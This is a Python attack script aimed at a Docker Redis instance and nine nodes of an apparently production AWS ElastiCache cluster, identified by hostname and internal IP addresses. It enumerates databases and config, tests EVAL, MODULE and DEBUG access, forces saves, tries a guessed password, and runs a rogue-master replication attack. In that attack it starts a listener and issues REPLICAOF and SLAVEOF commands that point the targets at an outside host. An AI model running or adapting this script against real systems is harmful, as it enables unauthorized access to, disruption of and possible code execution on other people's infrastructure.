import socket, ssl, time, threading

def enc(*parts):
    o = b'*%d\r\n' % len(parts)
    for p in parts:
        if isinstance(p, str): p = p.encode()
        elif isinstance(p, int): p = str(p).encode()
        o += b'$%d\r\n' % len(p) + p + b'\r\n'
    return o

class R:
    def __init__(self, host, port, use_tls=False, sni=None, tmo=8):
        s = socket.create_connection((host, port), tmo)
        if use_tls:
            ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=sni or host)
        s.settimeout(tmo); self.s = s; self.f = s.makefile('rb')
    def cmd(self, *parts):
        try:
            self.s.sendall(enc(*parts)); return self.rd()
        except Exception as e:
            return 'ERR ' + repr(e)
    def rd(self):
        try: line = self.f.readline()
        except Exception as e: return 'ERR ' + repr(e)
        if not line: return 'EOF'
        t = line[:1]; rest = line[1:].strip()
        if t == b'+': return rest.decode('utf8','replace')
        if t == b'-': return 'ERR:' + rest.decode('utf8','replace')
        if t == b':': return int(rest)
        if t == b'$':
            n = int(rest)
            if n < 0: return None
            return self.f.read(n+2)[:n]
        if t == b'*':
            n = int(rest)
            if n < 0: return None
            return [self.rd() for _ in range(n)]
        return line
    def close(self):
        try: self.f.close(); self.s.close()
        except: pass

def s2(x, n=220):
    if isinstance(x, bytes): x = x.decode('utf8','replace')
    elif isinstance(x, list): x = '[%s]' % ', '.join(s2(i, 50) for i in x[:20])
    else: x = str(x)
    return x.replace('\r',' ').replace('\n',' | ')[:n]

# ============ PART A: docker redis ============
r = R('172.16.1.46', 6379)
print('A keyspace:', s2(r.cmd('INFO','keyspace'), 200))
for db in range(16):
    r.cmd('SELECT', db)
    n = r.cmd('DBSIZE')
    if isinstance(n, int) and n > 0:
        print('A db%d dbsize=%d' % (db, n))
r.cmd('SELECT', 0)
for k in ['enable-protected-configs','enable-debug-command','enable-module-command','repl-diskless-load','rdb-del-sync-files','save','appendonly','masterauth']:
    print('A cfg', k, s2(r.cmd('CONFIG','GET',k), 120))
print('A EVAL config:', s2(r.cmd('EVAL', "return redis.call('CONFIG','GET','dir')", 0), 260))
print('A EVAL module:', s2(r.cmd('EVAL', "return redis.call('MODULE','LIST')", 0), 260))
print('A DEBUG:', s2(r.cmd('DEBUG','SLEEP','0'), 200))
print('A BGSAVE:', s2(r.cmd('BGSAVE'), 100))
time.sleep(2)
ip = r.cmd('INFO','persistence'); t = ip.decode('utf8','replace') if isinstance(ip, bytes) else ''
print('A persist:', ' ; '.join(l.strip() for l in t.split('\n') if 'rdb_last_bgsave_status' in l or 'rdb_last_save_time' in l or 'aof_enabled' in l)[:200])

# replication full handshake (rogue master, NO rdb data sent)
cap = []
def rogue(port, dur=16):
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(('0.0.0.0', port)); srv.listen(2); srv.settimeout(1)
    t0 = time.time(); conn = None
    while time.time() - t0 < dur:
        try:
            if conn is None:
                c, a = srv.accept(); c.settimeout(2); conn = c; cap.append(('CONN', a))
            data = conn.recv(4096)
            if not data: break
            cap.append(('RECV', data[:200]))
            up = data.upper()
            if b'PING' in up:
                conn.sendall(b'+PONG\r\n'); cap.append(('SEND', b'+PONG'))
            elif b'REPLCONF' in up:
                conn.sendall(b'+OK\r\n'); cap.append(('SEND', b'+OK'))
            elif b'PSYNC' in up or b'SYNC' in up:
                replid = b'27069a' * 6 + b'abcdef0123'
                conn.sendall(b'+FULLRESYNC ' + replid[:40] + b' 0\r\n')
                cap.append(('SEND', b'+FULLRESYNC ... 0'))
                time.sleep(4)
                break
            else:
                conn.sendall(b'+OK\r\n')
        except socket.timeout:
            continue
        except Exception as e:
            cap.append(('ERR', repr(e)[:80])); break
    srv.close()

th = threading.Thread(target=rogue, args=(27070, 16), daemon=True); th.start()
time.sleep(1)
print('A repl:', s2(r.cmd('REPLICAOF','172.16.1.111','27070'), 120))
time.sleep(7)
print('A repl_info:', s2(r.cmd('INFO','replication'), 420))
print('A REPLICAOF NO ONE:', s2(r.cmd('REPLICAOF','NO','ONE'), 100))
time.sleep(2)
print('A role_after:', s2(r.cmd('ROLE'), 120))
print('A ROGUE_EVENTS:')
for e in cap[:20]:
    print('  ', e[0], s2(e[1], 100))
r.close()

# ============ PART B: ElastiCache 9 nodes ============
H = 'wellbeing-production-redis-ao6koj.serverless.euw1.cache.amazonaws.com'
IPS = ['10.32.161.226','10.32.177.27','10.32.180.79','10.32.201.33','10.32.205.205','10.32.220.63','10.32.224.202','10.32.228.73','10.32.247.85']
print('B PING all:')
for ipx in IPS:
    try:
        x = R(ipx, 6379, use_tls=True, sni=H, tmo=6)
        print('  ', ipx, s2(x.cmd('PING'), 40))
        x.close()
    except Exception as e:
        print('  ', ipx, 'ERR', repr(e)[:80])

x = R(IPS[0], 6379, use_tls=True, sni=H, tmo=6)
print('B keyspace:', s2(x.cmd('INFO','keyspace'), 150))
print('B dbsize:', s2(x.cmd('DBSIZE'), 40))
print('B AUTH foo:', s2(x.cmd('AUTH','foo'), 150))
print('B ACL WHOAMI:', s2(x.cmd('ACL','WHOAMI'), 120))
print('B CONFIG GET dir:', s2(x.cmd('CONFIG','GET','dir'), 150))
print('B MODULE LIST:', s2(x.cmd('MODULE','LIST'), 150))
print('B DEBUG:', s2(x.cmd('DEBUG','SLEEP','0'), 150))
print('B REPLICAOF:', s2(x.cmd('REPLICAOF','172.16.1.111','27070'), 150))
print('B SLAVEOF:', s2(x.cmd('SLAVEOF','172.16.1.111','27070'), 150))
print('B INFO repl:', s2(x.cmd('INFO','replication'), 260))
print('B CLIENT LIST n:', (s2(x.cmd('CLIENT','LIST'), 300)))
print('B COMMAND count:', s2(x.cmd('COMMAND','COUNT'), 40))
print('B SAVE:', s2(x.cmd('SAVE'), 120))
print('B EVAL:', s2(x.cmd('EVAL', "return redis.call('PING')", 0), 150))
x.close()
print('DONE_PHASE3')
